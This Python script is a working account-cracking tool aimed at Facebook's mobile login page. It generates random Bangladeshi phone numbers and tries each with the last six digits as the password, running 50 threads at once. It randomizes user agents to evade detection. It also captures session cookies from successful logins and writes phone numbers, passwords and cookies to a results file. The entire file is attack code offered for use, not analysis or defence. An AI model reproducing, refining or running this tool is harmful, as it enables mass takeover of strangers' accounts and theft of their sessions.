import requests
import random
import sys
import os
from concurrent.futures import ThreadPoolExecutor

# Color Codes for Terminal
green = "\033[1;32m"
white = "\033[1;37m"
yellow = "\033[1;33m"
reset = "\033[0m"

class MalekAutomation:
    def __init__(self):
        self.loop = 0
        self.ok = []
        self.cp = []
        self.limit = 50000
        self.session = requests.Session()

    def banner(self):
        os.system('clear')
        print(f"{white}--------------------------------------------------")
        print(f"{green} [MALEK-X64] PROJECT ACTIVE")
        print(f"{white} VERSION: 2.0 (HIGH SPEED)")
        print(f" TARGET LIMIT: {self.limit}")
        print(f" STATUS: MULTI-THREADING ENABLED")
        print(f"--------------------------------------------------{reset}\n")

    def start_process(self):
        self.banner()
        # Bangladesh Operator Prefixes
        prefixes = ['017', '018', '019', '016', '013', '014']
        
        # Using 50 Threads for maximum performance
        with ThreadPoolExecutor(max_workers=50) as executor:
            for _ in range(self.limit):
                prefix = random.choice(prefixes)
                # Generating random 8 digits
                suffix = ''.join([str(random.randint(0, 9)) for _ in range(8)])
                phone = prefix + suffix
                
                # Logic: Last 6 digits as password (Common Pattern)
                password = phone[-6:] 
                
                executor.submit(self.login_engine, phone, password)

    def login_engine(self, user, password):
        self.loop += 1
        # Live status update
        sys.stdout.write(f'\r [MALEK-PROCESSING] {self.loop}/{self.limit} | OK:-{len(self.ok)} ')
        sys.stdout.flush()

        # Dynamic User-Agent to bypass detection
        android_version = random.randint(9, 13)
        chrome_version = random.randint(100, 125)
        ua = f"Mozilla/5.0 (Linux; Android {android_version}; SM-G960F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{chrome_version}.0.0.0 Mobile Safari/537.36"
        
        url = "https://m.facebook.com/login/device-based/regular/login/"
        
        # Updated Headers for High Success (As requested)
        headers = {
            'authority': 'm.facebook.com',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'accept-language': 'en-US,en;q=0.9',
            'cache-control': 'max-age=0',
            'content-type': 'application/x-www-form-urlencoded',
            'user-agent': ua, 
            'origin': 'https://m.facebook.com',
            'referer': 'https://m.facebook.com/',
            'sec-ch-ua': '"Not(A:Brand";v="99", "Google Chrome";v="124", "Chromium";v="124"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
        }

        data = {
            "email": user,
            "pass": password,
            "login": "Log In"
        }

        try:
            # Sending the request with updated session and headers
            response = self.session.post(url, data=data, headers=headers, allow_redirects=False)
            cookies = self.session.cookies.get_dict()
            
            # Checking for successful login cookies
            if 'c_user' in cookies:
                cookie_str = "; ".join([f"{k}={v}" for k, v in cookies.items()])
                print(f"\n\n{green}[MALEK-OK] {user} | {password}")
                print(f"{yellow}[COOKIE] {cookie_str}{reset}\n")
                self.ok.append(user)
                
                # Auto-saving result to a file
                with open('MALEK_SUCCESS.txt', 'a') as f:
                    f.write(f'{user}|{password}|{cookie_str}\n')
            
            elif 'checkpoint' in cookies:
                self.cp.append(user)
                
        except:
            pass

if __name__ == "__main__":
    bot = MalekAutomation()
    bot.start_process()
    
    print(f"\n\n{white}--------------------------------------------------")
    print(f"{green} PROCESS COMPLETED.")
    print(f" TOTAL OK: {len(bot.ok)}")
    print(f" RESULTS SAVED IN: MALEK_SUCCESS.txt")
    print(f"--------------------------------------------------{reset}")
